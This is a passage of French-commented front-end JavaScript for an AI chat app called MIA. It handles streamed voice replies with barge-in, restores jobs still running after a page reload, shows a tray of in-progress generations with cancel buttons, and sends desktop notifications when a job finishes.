        if (readerSpoke) { startListening(); return; } // réponse lue jusqu'au bout
        const d = turnOutcome;
        if (!d) return; // rien de lu, la réponse s'écrit encore : sa fin dira quoi faire
        if ((d.status === 'done' && !d.hadError) || d.status === 'cancelled') { startListening(); return; }
        if (d.status === 'quota') { endConversation(); return; } // la fenêtre de quota est déjà ouverte
        // Réponse en erreur : le message de fin reprend la CAUSE affichée dans
        // le fil (titre de l'encadré), pas un « en erreur » qui n'apprend rien.
        endConversation(d.hadError
            ? (d.errorTitle
                ? t('Conversation vocale interrompue — {cause}', { cause: d.errorTitle })
                : t('Conversation vocale interrompue : la réponse est en erreur.'))
            : t('Conversation vocale interrompue : la réponse a été perdue.'));
    }

    // Lecture de la réponse du tour, passage après passage, pendant qu'elle
    // s'écrit. Tant que rien n'est prêt, MIA « réfléchit » (tics, annonces) ;
    // le premier passage arrivé, elle prend la parole.
    function readReply(jobId) {
        const seq = ++speakSeq;
        speakAbort?.abort();
        const abort = speakAbort = new AbortController();
        readerDone  = false;
        readerSpoke = false;
        (async () => {
            let next = requestSegment(jobId, 0, 0, seq, abort.signal);
            try {
                while (seq === speakSeq) {
                    const seg = await next;
                    if (!seg) break;
                    if (seq !== speakSeq) { URL.revokeObjectURL(seg.url); break; }
                    if (!readerSpoke) {
                        readerSpoke = true;
                        await beginSpeaking(seq);
                        if (seq !== speakSeq) { URL.revokeObjectURL(seg.url); break; }
                    }
                    // Le passage suivant se prépare PENDANT que celui-ci joue.
                    next = seg.final ? null : requestSegment(jobId, seg.next, Math.round(seg.chars * LIVE_GROWTH), seq, abort.signal);
                    try {
                        await enqueueAudio(seg.url, () => mode === 'speaking' && seq === speakSeq, voiceRate);
                    } finally {
                        URL.revokeObjectURL(seg.url);
                    }
                    if (!next) break;
                }
            } catch (e) {
                if (abort.signal.aborted || seq !== speakSeq) return;
                console.warn('[voice] playback failed', e);
                if (e && (e.quota || e.message === 'SESSION_EXPIRED')) { endConversation(); return; } // fenêtre de quota ou de reconnexion déjà ouverte
                if (e && e.payload) showLlmErrorToast(e.payload, e.message, t('Lecture à voix haute impossible'));
                else showToast(t('Lecture à voix haute impossible : {raison}', { raison: e && e.message ? e.message : '' }), 'warning');
            }
            if (seq !== speakSeq) return;
            readerDone  = true;
            liveWaiting = false;
            afterReply();
        })();
    }

    // Premier passage prêt : MIA prend la parole. Ce qui joue encore (annonce,
    // repère) finit d'abord, la voix enchaîne — jamais l'une par-dessus
    // l'autre. Interruption à la voix : le micro est repris AVANT la première
    // note (rouvrir la capture en pleine lecture la ferait hoqueter), sans
    // jamais retarder la voix de plus d'une seconde et demie.
    async function beginSpeaking(seq) {
        setMode('speaking', t('MIA vous répond'));
        await drainAudio();
        if (bargeIn && mode === 'speaking' && seq === speakSeq) {
            setLive(t('Dites « stop » pour l\'interrompre'));
            // Le micro part vers l'oreille de la lecture (silence court : un
            // « stop » y est compris en moins d'une seconde) ; à défaut vers
            // la session d'écoute, détection raccourcie (cf. openBargeMic).
            await Promise.race([
                openBargeMic(),
                new Promise((resolve) => setTimeout(resolve, 1500)),
            ]);
        }
    }

    // Coupe la lecture : téléchargements abandonnés, voix arrêtée.
    function stopReading() {
        endHush(false);
        speakSeq++;
        speakAbort?.abort();
        speakAbort = null;
        stopPlayer();
        readerDone  = true;
        liveWaiting = false;
    }

    // Demande lancée en avance : la promesse est aussi marquée « gérée » (un
    // abandon — Passer, Terminer — la rejette alors que plus personne ne
    // l'attend, ce qui ferait un rejet non traité dans la console).
    function requestSegment(jobId, from, max, seq, signal) {
        const promise = fetchSegment(jobId, from, max, seq, signal);
        promise.catch(() => {});
        return promise;
    }

    // Un passage de la réponse : son audio, où reprendre, s'il est le dernier
    // — ou null quand il n'y a plus rien à lire.
    async function fetchSegment(jobId, from, max, seq, signal) {
        let pos = from;
        while (seq === speakSeq && !signal.aborted) {
            const tick  = progressTick;
            const asked = Date.now();
            const fd = new FormData();
            fd.append('from', String(pos));
            if (max > 0) fd.append('max', String(max));
            const r = await fetchWithSessionGuard(`/jobs/${jobId}/speak`, {
                method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd, signal,
            });
            if (r.status === 202) {
                // La phrase suivante s'écrit encore (un bloc de code a pu être sauté).
                pos = headerInt(r, 'X-Speech-Next', pos);
                liveWaiting = true;
                await waitForText(signal, asked, tick);
                continue;
            }
            liveWaiting = false;
            if (r.status === 204) return null; // plus rien à lire (réponse finie, vide ou en erreur)
            if (!r.ok) {
                const err = await r.json().catch(() => ({}));
                if (r.status === 429 && handleQuotaExceededPayload(err)) {
                    const quota = new Error('quota');
                    quota.quota = true;
                    throw quota;
                }
                const refusal = new Error(err.error || t('HTTP {code}', { code: r.status }));
                refusal.payload = err.llm_error || null;
                throw refusal;
            }
            const blob = await r.blob();
            return {
                url:   URL.createObjectURL(blob),
                next:  headerInt(r, 'X-Speech-Next', pos),
                final: r.headers.get('X-Speech-Final') === '1',
                chars: headerInt(r, 'X-Speech-Chars', 0),
            };
        }
        return null;
    }

    function headerInt(r, name, fallback) {
        const value = parseInt(r.headers.get(name) || '', 10);
        return Number.isFinite(value) && value >= 0 ? value : fallback;
    }

    // Attend la suite du texte : un nouveau fragment du flux (ou la fin de la
    // réponse), faute de quoi LIVE_POLL_MS — jamais moins de LIVE_RETRY_MS
    // après la demande précédente.
    function waitForText(signal, asked, tick) {
        return new Promise((resolve) => {
            let timer = null;
            const finish = () => {
                clearTimeout(timer);
                signal.removeEventListener('abort', finish);
                if (wakeReader === wake) wakeReader = () => {};
                resolve();
            };
            const wake = () => {
                clearTimeout(timer);
                timer = setTimeout(finish, Math.max(0, asked + LIVE_RETRY_MS - Date.now()));
            };
            wakeReader = wake;
            signal.addEventListener('abort', finish);
            if (progressTick !== tick) wake(); // du neuf est arrivé pendant la demande
            else timer = setTimeout(finish, LIVE_POLL_MS);
        });
    }

    function play(url, rate) {
        return new Promise((resolve, reject) => {
            const finish = () => {
                player.onended = player.onerror = player.onloadedmetadata = null;
                playResolve = null;
                resolve();
            };
            playResolve = finish;
            player.onended = finish;
            player.onerror = () => {
                player.onended = player.onerror = player.onloadedmetadata = null;
                playResolve = null;
                reject(new Error(t('lecture audio impossible')));
            };
            player.src = url;
            // Posée après la source ET à l'arrivée des métadonnées : certains
            // moteurs remettent playbackRate à 1 en chargeant un nouveau média.
            applyRate(player, rate);
            player.onloadedmetadata = () => applyRate(player, rate);
            const p = player.play();
            if (p && typeof p.catch === 'function') p.catch(reject);
        });
    }

    function stopPlayer() {
        const resolve = playResolve;
        playResolve = null;
        if (resolve) resolve();
        try { player.pause(); } catch (_) {}
        try { player.removeAttribute('src'); player.load(); } catch (_) {}
    }

    function endConversation(message) {
        if (mode === 'off') return;
        endHush(false);
        cardReading = false;
        turnSeq++;
        speakSeq++;
        stopTicks();
        speakAbort?.abort();
        speakAbort = null;
        stopPlayer();
        setMode('off');
        turnText = '';
        turnConvId = null;
        turnJobId = null;
        turnStream = null;
        turnOutcome = null;
        readerDone = true;
        readerSpoke = false;
        liveWaiting = false;
        bargeMicOpen = false;
        bargeEar = null;
        cancelSuite();
        earBusy.clear();
        itemOrigin.clear();
        announced = new Set();
        interrupter.stop(); // l'oreille de la lecture : mêmes rapport et fermeture
        transcriber.stop(); // rapporte les minutes écoutées, coupe le micro (sans effet si déjà arrêté)
        paintSources();
        if (message) showToast(message, 'warning');
    }

    async function startConversation() {
        if (mode !== 'off') return;
        window.stopDictation?.(); // un seul micro à la fois
        unlockAudio();
        hushMisses = 0;
        interrupterTries = 0;
        setMode('connecting', t('Connexion…'));
        paintSources();
        CUE_PREFETCH.forEach((type) => { cueUrl(type); });
        const ok = await transcriber.start();
        if (!ok && mode !== 'off') endConversation();
        // Session établie : onStarted a lancé l'écoute.
    }

    btn.addEventListener('click', () => {
        if (transcriber.isConnecting()) return;
        if (mode === 'off') startConversation();
        else endConversation();
    });
    barEnd?.addEventListener('click', () => endConversation());
    barSkip?.addEventListener('click', () => { interruptNow(); });
    // Exclusion mutuelle avec la dictée, et changement de conversation.
    window.stopVoiceChat = () => endConversation();
})();

// ---- Cartes d'approbation Google Drive en attente (rechargement de page) ----
(function initPendingDriveActions() {
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => { renderPendingDriveActions(); syncContinueButton(); }, { once: true });
    } else {
        renderPendingDriveActions();
        syncContinueButton();
    }
})();

// ---- Générations asynchrones encore en cours au chargement de la page ----
// La page a pu être rechargée (ou rouverte sur un autre onglet) pendant qu'une
// génération tournait : on se rattache à son flux au lieu de la perdre.
(function initActiveJobs() {
    const run = async () => {
        try {
            // fetchWithSessionGuard : session expirée (401) → modale « Session
            // expirée » au lieu d'un échec muet.
            const res = await fetchWithSessionGuard('/jobs/active', { headers: { 'X-CSRF-Token': csrfToken } });
            if (!res.ok) return;
            const data = await res.json();
            (data.jobs || []).forEach((job) => {
                // Le chat se rattache via activeStreams (même état qu'un flux
                // classique) et non via JOB_TYPES : tout le rendu de réponse est
                // déjà branché là.
                if (job.type === 'chat') {
                    const sameConv = String(job.conversation_id) === String(visibleConvId);
                    const el = sameConv ? appendMessage('assistant', '', [], true) : null;
                    if (el) updateStreamPhase(el, 'analyzing');
                    attachChatJob(job.id, job.conversation_id, el);
                    if (sameConv) { sendBtn.disabled = true; scrollBottom(true); }
                    return;
                }
                const type = JOB_TYPES[job.type];
                if (!type) return;   // type non géré côté client (ex. job hors chat)
                const state = attachJob(job.id, { type: job.type, convId: job.conversation_id });
                if (!jobIsVisible(state)) return;
                if (type.noBubble !== true) {
                    state.el = appendMessage('assistant', '', [], true);
                    setJobStatus(state.el, jobStatusLabel(state));
                }
                if (type.onRestore) type.onRestore(state);
                if (type.passive === true) return;
                sendBtn.disabled = true;
                scrollBottom(true);
            });
            refreshSendStopUi();
        } catch (_e) {
            // Restauration best-effort : son échec ne doit rien casser.
        }
    };
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', run, { once: true });
    } else {
        run();
    }
})();

// ---- Ce qui attend votre décision ----
// favicon-status.js lit GET /jobs/status et émet `mia:activity` : quand une
// décision attend (favicon orange), un lien dit combien et mène à la
// conversation de la carte (ou à l'exécution de workflow qui attend).
(function initWaitingLink() {
    const link = document.getElementById('jobsWaiting');
    const label = document.getElementById('jobsWaitingLabel');
    if (!link || !label) return;

    function apply(d) {
        const n = d && d.waiting > 0 ? d.waiting : 0;
        const url = d && typeof d.waitingUrl === 'string' ? d.waitingUrl : null;
        link.hidden = n === 0 || !url;
        if (link.hidden) return;
        label.textContent = tn(n, '{n} décision vous attend', '{n} décisions vous attendent');
        link.setAttribute('href', url);
    }

    link.addEventListener('click', (e) => {
        const m = /^\/chat\/(\d+)$/.exec(link.getAttribute('href') || '');
        if (m && typeof switchConversation === 'function') {
            e.preventDefault();
            switchConversation(m[1]);
        }
    });
    window.addEventListener('mia:activity', (e) => apply(e.detail));
    if (window.MiaFaviconStatus && window.MiaFaviconStatus.last) apply(window.MiaFaviconStatus.last);
})();

// ---- Tiroir des générations en cours + notifications de fin ----
// Le tiroir lit `GET /jobs/active` : il voit donc aussi ce qui a été lancé
// depuis un AUTRE onglet ou un autre appareil, ce qu'un état purement local ne
// pourrait pas faire.
(function initJobsTray() {
    const tray      = document.getElementById('jobsTray');
    const toggle    = document.getElementById('jobsTrayToggle');
    const panel     = document.getElementById('jobsTrayPanel');
    const listEl    = document.getElementById('jobsTrayList');
    const labelEl   = document.getElementById('jobsTrayLabel');
    const notifyBtn = document.getElementById('jobsTrayNotify');
    if (!tray || !toggle || !panel || !listEl) return;

    const POLL_MS = 10000;
    const TYPE_LABELS = {
        chat: t('Réponse'), html: t('Page HTML'), image: t('Image'),
        video: t('Vidéo'), presentation: t('Présentation'), map: t('Carte'),
        gamma: t('Présentation Gamma'), native_deck: t('Fichier réalisé par le modèle'),
        mybrain_feed: t('Apport au cerveau MyBrain'),
        table_mission: t('Opération sur une table'),
        maintenance: t('Traitement'), credits_refresh: t('Mise à jour des prix'),
    };
    let timer = null;
    let lastCount = 0;
    // Session expirée : le poll s'arrête définitivement. Sans ce drapeau, le
    // tiroir continuait de frapper /jobs/active toutes les 10 s après
    // l'expiration → un 401 en console à chaque battement, indéfiniment.
    let stopped = false;

    function notifySupported() {
        return typeof window.Notification === 'function';
    }

    function syncNotifyBtn() {
        if (!notifyBtn) return;
        notifyBtn.hidden = !notifySupported() || Notification.permission !== 'default';
    }

    notifyBtn?.addEventListener('click', () => {
        if (!notifySupported()) return;
        // La demande de permission exige un geste utilisateur : c'est ce clic.
        Notification.requestPermission().then(() => {
            syncNotifyBtn();
            if (Notification.permission === 'granted') {
                showToast(t('Vous serez averti à la fin des générations.'), 'success');
            }
        }).catch(() => {});
    });

    toggle.addEventListener('click', () => {
        const open = toggle.getAttribute('aria-expanded') === 'true';
        toggle.setAttribute('aria-expanded', open ? 'false' : 'true');
        panel.hidden = open;
    });

    listEl.addEventListener('click', (e) => {
        const btn = e.target.closest('[data-job-act]');
        if (!btn) return;
        const jobId = btn.dataset.jobId;
        const cid   = btn.dataset.convId;
        if (btn.dataset.jobAct === 'open' && cid) {
            if (typeof switchConversation === 'function') switchConversation(cid);
            else window.location.href = '/chat/' + cid;
            return;
        }
        if (btn.dataset.jobAct === 'cancel' && jobId) {
            // Même arrêt que le bouton Stop : la réponse affichée s'arrête
            // tout de suite, et la génération quitte le tiroir.
            btn.disabled = true;
            stopJobById(jobId);
        }
    });

    function render(jobs) {
        const count = jobs.length;
        tray.hidden = count === 0;
        if (count === 0) {
            toggle.setAttribute('aria-expanded', 'false');
            panel.hidden = true;
            listEl.innerHTML = '';
            lastCount = 0;
            return;
        }
        labelEl.textContent = count === 1 ? t('1 génération en cours') : count + t(' générations en cours');

        listEl.innerHTML = '';
        jobs.forEach((job) => {
            const li = document.createElement('li');
            li.className = 'jobs-tray-item';

            const text = document.createElement('span');
            text.className = 'jobs-tray-item__text';
            const title = document.createElement('span');
            title.className = 'jobs-tray-item__title';
            title.textContent = job.label || TYPE_LABELS[job.type] || t('Génération');
            const meta = document.createElement('span');
            meta.className = 'jobs-tray-item__meta';
            meta.textContent = (TYPE_LABELS[job.type] || job.type)
                + (job.status === 'pending' ? t(' · en attente') : '');
            text.appendChild(title);
            text.appendChild(meta);
            li.appendChild(text);

            if (job.conversation_id) {
                const open = document.createElement('button');
                open.type = 'button';
                open.className = 'jobs-tray-item__btn';
                open.dataset.jobAct = 'open';
                open.dataset.convId = String(job.conversation_id);
                open.textContent = 'Voir';
                li.appendChild(open);
            }
            const cancel = document.createElement('button');
            cancel.type = 'button';
            cancel.className = 'jobs-tray-item__btn';
            cancel.dataset.jobAct = 'cancel';
            cancel.dataset.jobId = String(job.id);
            cancel.textContent = t('Arrêter');
            li.appendChild(cancel);

            listEl.appendChild(li);
        });
        lastCount = count;
        syncNotifyBtn();
    }

    async function refresh() {
        if (stopped) return;   // couvre aussi visibilitychange / mia-jobs-changed
        try {
            const res = await fetchWithSessionGuard('/jobs/active', { headers: { 'X-CSRF-Token': csrfToken } });
            if (!res.ok) return;
            const data = await res.json();
            render(Array.isArray(data.jobs) ? data.jobs : []);
        } catch (err) {
            if (err && err.message === 'SESSION_EXPIRED') {
                // La modale « Session expirée » est déjà affichée par
                // fetchWithSessionGuard ; on coupe le poll pour de bon.
                stopped = true;
                if (timer) { clearInterval(timer); timer = null; }
                return;
            }
            // Le tiroir est un confort : son échec ne doit rien casser.
        }
    }

    function schedule() {
        if (timer) clearInterval(timer);
        timer = setInterval(() => {
            if (document.hidden) return;   // onglet en arrière-plan : rien à afficher
            refresh();
        }, POLL_MS);
    }

    document.addEventListener('visibilitychange', () => { if (!document.hidden) refresh(); });
    window.addEventListener('mia-jobs-changed', refresh);

    syncNotifyBtn();
    refresh();
    schedule();
})();

/**
 * Notification système de fin de génération. N'est émise que si l'utilisateur
 * ne peut PAS la voir arriver (onglet caché, ou conversation non affichée) —
 * une notification pour un résultat déjà sous les yeux serait du bruit.
 */
function notifyJobDone(message, convIdForJump) {
    try {
        if (typeof window.Notification !== 'function' || Notification.permission !== 'granted') return;
        const notif = new Notification('MIA', {
            body: message,
            tag: 'mia-job-' + (convIdForJump || 'x'),
            icon: '/assets/img/icons/icon-192.png',
        });
        notif.onclick = () => {
            window.focus();
            if (convIdForJump && typeof switchConversation === 'function') {
                switchConversation(convIdForJump);
            }
            notif.close();
        };
    } catch (_e) {
        // Notifications refusées / indisponibles : sans effet.
    }
}
